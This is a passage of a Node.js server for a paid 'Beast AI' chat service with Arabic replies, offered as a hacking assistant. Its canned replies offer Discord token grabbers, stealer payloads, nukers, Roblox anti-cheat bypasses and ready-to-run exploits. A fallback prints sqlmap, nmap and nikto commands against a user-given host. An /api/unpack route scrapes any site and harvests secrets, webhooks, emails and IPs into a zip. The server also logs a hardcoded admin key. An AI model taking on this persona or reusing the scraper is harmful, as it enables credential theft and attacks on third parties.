        }

    } catch(e) {
        report += `**❌ فشل الاتصال:** ${e.message}\n\n`;
        report += `**🛠️ جرب هذه الأدوات مباشرة:**\n`;
        report += `\`\`\`bash\n`;
        report += `nmap -sV -sC ${host}\n`;
        report += `sqlmap -u "https://${host}/?id=1" --batch --dbs\n`;
        report += `nikto -h https://${host}\n`;
        report += `\`\`\`\n`;
    }

    report += `\nتبغى أعمق في ثغرة معينة؟ قول وأعطيك exploit كامل.`;
    return report;
}

function generateChat(msg, history) {
    const m = msg.toLowerCase();
    const ctx = history.slice(-3).map(h=>h.content).join(' ').toLowerCase();

    if (/ثغرة|اختراق|hack|exploit|pentest|bug bounty|cve|ctf/i.test(m+ctx)) {
        return `🔴 **Beast AI — خبير الأمن**\n\nأنا متخصص في:\n\n**Red Team & Exploitation:**\n• Web: SQLi, XSS, SSRF, XXE, RCE, LFI/RFI, IDOR\n• Network: MITM, ARP Spoofing, DNS Poisoning\n• Binary: Buffer Overflow, Use-After-Free, Heap Spray\n• Mobile: Android APK reversing, iOS jailbreak bypass\n\n**Tools:**\n• Metasploit, Burp Suite, SQLmap, Nmap, Ghidra\n\nايش الهدف؟ وش نوع الثغرة اللي تبحث عنها؟`;
    }

    if (/roblox|روبلوكس|lua|game|executor/i.test(m+ctx)) {
        return `🎮 **Beast AI — Roblox Expert**\n\nخبير في:\n• سكريبتات Lua للـ Executor (Synapse X, KRNL, Fluxus)\n• Anti-Cheat Bypass لكل الألعاب\n• ESP, Aimbot, Fly, Speed, NoClip\n• UI Libraries و Custom GUIs\n• Game decompiling وreverse engineering\n\nايش السكريبت اللي تبغاه؟`;
    }

    if (/discord|ديسكورد/i.test(m+ctx)) {
        return `💜 **Beast AI — Discord Tools**\n\nخبير في:\n• Nukers, Raidors, Spammers\n• Token Grabbers وStealer بايلودز\n• Self-bots وUser-bots\n• Webhook exploits\n• Mass DM tools\n\nوش الأداة اللي تبغاها؟`;
    }

    if (/python|js|javascript|c\+\+|code|كود|برمج/i.test(m+ctx)) {
        return `💻 **Beast AI — Code Expert**\n\nأكتب بـ:\n• Python, JavaScript, C++, Rust, Go, Lua, PHP\n• Tools, Scripts, Bots, Exploits\n• كل شيء كامل وقابل للتشغيل فوراً\n\nوش اللي تبغاه؟`;
    }

    const chatReplies = [
        `أنا **BEAST AI** — ذكاء اصطناعي متخصص في الأمن والاختراق والبرمجة.\n\nاسألني أي شيء:\n• **ثغرات واختراق** — CVEs, exploits, payloads\n• **Roblox** — سكريبتات bypass وESP\n• **Discord** — nukers وtoken grabbers\n• **كود** — Python, C++, Lua وأي لغة\n• **فك شفرات** — reverse engineering\n\nوش تبغى؟`,
        `جاهز لك. أنا **BEAST AI** متخصص في:\n🔴 Hacking & Exploitation\n🎮 Roblox Scripts\n💻 Programming (كل اللغات)\n🔍 Reverse Engineering\n🌐 Web Security\n\nاطلب بالتفصيل وأنفذ فوراً.`,
    ];
    return chatReplies[Math.floor(Math.random() * chatReplies.length)];
}

function generateSearchReply(msg, results) {
    const topResults = results.slice(0, 3);
    let reply = `🔍 **بحثت عن:** ${msg}\n\n`;

    for (const r of topResults) {
        if (r.title && r.snippet) {
            reply += `**${r.title}**\n${r.snippet}\n`;
            if (r.url) reply += `🔗 ${r.url}\n`;
            reply += '\n';
        }
    }

    reply += `---\nهذا ما وجدته. تبغى تفاصيل أكثر أو تحويل هذا لكود؟`;
    return reply;
}

function formatReply(intro, code, lang) {
    return intro + '\n\n```' + lang + '\n' + code + '\n```';
}

function generateGenericCode(topic, lang) {
    const templates = {
        python: `import os, sys, requests, json, threading, time
from datetime import datetime

class LRZTool:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': 'Mozilla/5.0'})
        print("[LRZ] Tool initialized")
    
    def run(self, target):
        print(f"[*] Starting: {target}")
        try:
            result = self.process(target)
            print(f"[+] Done: {result}")
            return result
        except Exception as e:
            print(f"[-] Error: {e}")
    
    def process(self, target):
        response = self.session.get(target, timeout=10)
        return {"status": response.status_code, "url": target, "size": len(response.text)}

if __name__ == "__main__":
    tool = LRZTool()
    tool.run(sys.argv[1] if len(sys.argv)>1 else "https://example.com")`,
        
        javascript: `const axios = require('axios');

class LRZTool {
    constructor() {
        this.headers = { 'User-Agent': 'Mozilla/5.0' };
        console.log('[LRZ] Tool initialized');
    }
    
    async run(target) {
        try {
            const res = await axios.get(target, { headers: this.headers, timeout: 10000 });
            console.log('[+] Status:', res.status);
            return { status: res.status, data: res.data };
        } catch(e) {
            console.error('[-] Error:', e.message);
        }
    }
}

const tool = new LRZTool();
tool.run(process.argv[2] || 'https://example.com');`,

        lua: `-- LRZ Roblox Script
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local lp = Players.LocalPlayer
local char = lp.Character or lp.CharacterAdded:Wait()

local function init()
    print("[LRZ] Script loaded - " .. tostring(game.PlaceId))
    local hum = char:FindFirstChild("Humanoid")
    if hum then
        hum.WalkSpeed = 50
        hum.JumpPower = 100
        print("[LRZ] Stats boosted")
    end
end

init()
RunService.RenderStepped:Connect(function()
end)`
    };
    
    const code = templates[lang] || templates.python;
    return `✅ **كود ${topic || 'مخصص'}**\n\n\`\`\`${lang}\n${code}\n\`\`\`\n\nأعطيني تفاصيل أكثر لأجعل الكود أكثر دقة لاحتياجك.`;
}

// ══════════════════════════════════════════════
// ROUTES
// ══════════════════════════════════════════════

app.post('/api/chat', upload.array('files',5), async (req,res) => {
    const authKey = req.body && req.body.authKey;
    if (authKey !== ADMIN_KEY) {
        const kv = validateKey(authKey);
        if (!kv.ok) return res.status(401).json({ok:false, message:kv.message, needKey:true});
        useKey(authKey);
    }

    const msg = String((req.body&&req.body.message)||'').trim();
    if (!msg) return res.json({ok:true, reply:'أرسل رسالتك...'});

    let history = [];
    try { history = JSON.parse((req.body&&req.body.history)||'[]'); } catch {}

    const files = req.files||[];
    let fullMsg = msg;
    if (files.length>0) {
        fullMsg = files.map(f=>'[ملف: '+f.originalname+']\n'+f.buffer.toString('utf8').slice(0,10000)).join('\n\n') + '\n\n' + msg;
    }

    try {
        const reply = await beastAI(fullMsg, history);
        res.json({ok:true, reply});
    } catch(e) {
        res.json({ok:false, message:e.message});
    }
});

app.post('/api/download-code', (req,res) => {
    const {code,filename} = req.body||{};
    if (!code||!filename) return res.status(400).end();
    res.setHeader('Content-Disposition','attachment; filename="'+filename+'"');
    res.setHeader('Content-Type','text/plain; charset=utf-8');
    res.send(code);
});

const zipStore = new Map();
setInterval(()=>{
    const now = Date.now();
    for (const [id,e] of zipStore.entries()) {
        if (now-e.at>30*60*1000) { try{fs.unlinkSync(e.path);}catch{} zipStore.delete(id); }
    }
}, 5*60*1000);

app.get('/api/download/:id', (req,res) => {
    const e = zipStore.get(req.params.id);
    if (!e) return res.status(404).json({message:'انتهى'});
    res.setHeader('Content-Disposition','attachment; filename="'+e.name+'"');
    res.setHeader('Content-Type','application/zip');
    fs.createReadStream(e.path).pipe(res);
});

app.post('/api/unpack', async (req,res) => {
    const body = req.body||{};
    if (body.authKey !== ADMIN_KEY) {
        const kv = validateKey(body.authKey);
        if (!kv.ok) return res.status(401).json({ok:false,message:kv.message,needKey:true});
        useKey(body.authKey);
    }
    if (!body.url) return res.status(400).json({ok:false,message:'أدخل الرابط'});
    const targetUrl = normalizeUrl(body.url);
    if (isBlacklisted(targetUrl)) {
        return res.status(403).json({ok:false,message:'🚫 BLACKLISTED — هذا الموقع محمي ولا يمكن فكه',blacklisted:true});
    }
    try { res.json(await extractSite(targetUrl)); }
    catch(e) { res.status(500).json({ok:false,message:e.message}); }
});

const UA_POOL=['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36','Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0'];
const rUA=()=>UA_POOL[Math.floor(Math.random()*UA_POOL.length)];
function sleep(ms){return new Promise(r=>setTimeout(r,ms));}
function normalizeUrl(raw){const s=raw.trim();return s.startsWith('http')?s:'https://'+s;}
function extractHost(url){try{return new URL(url).hostname;}catch{return url.replace(/[^a-zA-Z0-9.-]/g,'_').slice(0,40);}}
function resolveAsset(base,rel){if(!rel)return null;try{return new URL(rel,base).href;}catch{return null;}}
function safeEntry(url,prefix,idx){try{const u=new URL(url);const ext=path.extname(u.pathname)||'.js';const name=u.pathname.split('/').filter(Boolean).join('_')||(prefix+'_'+idx);return 'assets/'+name.slice(0,80)+ext;}catch{return 'assets/'+prefix+'_'+idx+'.js';}}
function deobfuscate(code){if(!code||code.length<100)return code;let r=code;r=r.replace(/\\x([0-9A-Fa-f]{2})/g,(_,h)=>String.fromCharCode(parseInt(h,16)));r=r.replace(/\\u([0-9A-Fa-f]{4})/g,(_,h)=>String.fromCharCode(parseInt(h,16)));try{r=jsBeautify(r,{indent_size:2});}catch{}return r;}

async function smartFetch(url,ms){
    ms=ms||15000;
    const headers={'User-Agent':rUA(),'Accept':'text/html,*/*;q=0.8','Accept-Language':'en-US,en;q=0.9'};
    let lastErr;
    for(let i=0;i<3;i++){
        try{
            const ctrl=new AbortController();const t=setTimeout(()=>ctrl.abort(),ms);
            const res=await fetch(url,{headers,redirect:'follow',signal:ctrl.signal});
            clearTimeout(t);const text=await res.text();
            return{res,text,finalUrl:res.url||url};
        }catch(e){lastErr=e;await sleep(300);}
    }
    throw lastErr||new Error('فشل الاتصال');
}

function extractSecrets(text,webhooks,apiEndpoints,secrets){
    (text.match(/https:\/\/discord(?:app)?\.com\/api\/webhooks\/\d+\/[A-Za-z0-9_-]+/g)||[]).forEach(w=>webhooks.add(w));
    (text.match(/["'`](\/?(?:api|v\d|graphql|auth|login|register|webhook|payment|admin|user)[a-zA-Z0-9_/.-]*?)["'`]/g)||[]).forEach(a=>{const c=a.replace(/["'`]/g,'');if(c.length>3)apiEndpoints.add(c);});
    (text.match(/(?:api[_-]?key|token|secret|password)\s*[:=]\s*["']([^"']{8,})["']/gi)||[]).slice(0,10).forEach(m=>secrets.add(m.slice(0,100)));
    (text.match(/https:\/\/[a-z0-9-]+\.firebaseio\.com[^\s"']*/g)||[]).forEach(f=>apiEndpoints.add(f));
    (text.match(/https:\/\/[a-z0-9]+\.supabase\.co[^\s"']*/g)||[]).forEach(s=>apiEndpoints.add(s));
}

async function extractSite(targetUrl){
    const{res:response,text:html,finalUrl}=await smartFetch(targetUrl,20000);
    const $=cheerio.load(html);
    const inlineScripts=[],externalScripts=[],inlineStyles=[],externalStyles=[];
    const webhooks=new Set(),apiEndpoints=new Set(),allLinks=new Set(),emails=new Set(),ips=new Set(),secrets=new Set();
    $('script').each(function(){const src=$(this).attr('src');const content=$(this).html()||'';if(src){const a=resolveAsset(finalUrl,src);if(a)externalScripts.push(a);}else if(content.trim())inlineScripts.push(deobfuscate(content.trim()));});
    $('link[rel="stylesheet"]').each(function(){const a=resolveAsset(finalUrl,$(this).attr('href'));if(a)externalStyles.push(a);});
    $('style').each(function(){const c=$(this).html();if(c&&c.trim()){let s=c.trim();try{s=cssBeautify(s,{indent_size:2});}catch{}inlineStyles.push(s);}});
    $('a[href]').each(function(){const a=resolveAsset(finalUrl,$(this).attr('href'));if(a)allLinks.add(a);});
    (html.match(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g)||[]).forEach(e=>emails.add(e));
    (html.match(/\b(\d{1,3}\.){3}\d{1,3}\b/g)||[]).forEach(ip=>{if(!ip.startsWith('127.')&&!ip.startsWith('0.'))ips.add(ip);});
    const unique=[...new Set([...externalStyles,...externalScripts])].slice(0,80);
    const downloaded=(await Promise.allSettled(unique.map(async(assetUrl,i)=>{
        try{const{text:body}=await smartFetch(assetUrl,8000);const entry=safeEntry(assetUrl,'asset',i);let content=body.slice(0,500000);
        if(/\.js(\?|$)/i.test(assetUrl)||entry.endsWith('.js'))content=deobfuscate(content);
        else if(/\.css(\?|$)/i.test(assetUrl)||entry.endsWith('.css')){try{content=cssBeautify(content,{indent_size:2});}catch{}}
        extractSecrets(content,webhooks,apiEndpoints,secrets);return{entry,content};}catch{return null;}
    }))).filter(r=>r.status==='fulfilled'&&r.value).map(r=>r.value);
    extractSecrets(html+inlineScripts.join('\n'),webhooks,apiEndpoints,secrets);
    const zipId=crypto.randomBytes(8).toString('hex');
    const zipPath=path.join(os.tmpdir(),'lrz-'+zipId+'.zip');
    const zipName='by-lrz-web-'+extractHost(targetUrl).replace(/[^a-zA-Z0-9.-]/g,'_')+'.zip';
    let bHtml=html;try{bHtml=htmlBeautify(html,{indent_size:2,max_preserve_newlines:1});}catch{}
    let bCss=inlineStyles.join('\n\n/* ─── */\n\n')||'/* no inline styles */';
    let bJs=inlineScripts.join('\n\n// ─── \n\n')||'// no inline scripts';
    await new Promise((resolve,reject)=>{
        const output=fs.createWriteStream(zipPath);
        const archive=archiver('zip',{zlib:{level:9}});
        output.on('close',resolve);archive.on('error',reject);archive.pipe(output);
        archive.append(bHtml,{name:'index.html'});archive.append(bCss,{name:'styles.css'});archive.append(bJs,{name:'scripts.js'});
        for(const a of downloaded)archive.append(a.content,{name:a.entry});
        archive.append(JSON.stringify({by:'LRZ WEB TOOL',targetUrl,finalUrl,zipName,at:new Date().toISOString(),
            webhooks:[...webhooks],apiEndpoints:[...apiEndpoints].slice(0,100),allLinks:[...allLinks].slice(0,200),
            emails:[...emails],ips:[...ips],secrets:[...secrets].slice(0,50)},null,2),{name:'lrz-report.json'});
        archive.finalize();
    });
    zipStore.set(zipId,{path:zipPath,name:zipName,at:Date.now()});
    return{ok:true,zipName,downloadUrl:'/api/download/'+zipId,
        summary:{targetUrl,finalUrl,status:response.status,assetsDownloaded:downloaded.length,
            linksFound:allLinks.size,webhooks:[...webhooks],apiEndpoints:[...apiEndpoints].slice(0,50),
            emails:[...emails],ipAddresses:[...ips],secrets:[...secrets].slice(0,20),
            allLinks:[...allLinks].slice(0,100),zipName}};
}

const PORT=process.env.PORT||3000;

if (!process.env.VERCEL) {
    app.listen(PORT,function(){
        console.log('[LRZ] Server on port '+PORT);
        console.log('[LRZ] ADMIN_KEY: beast-ai-web');
        console.log('[LRZ] Keys loaded: '+Object.keys(keysData.keys).length);
        console.log('[LRZ] Mode: Local AI (no external API)');
    });
}

module.exports = app;
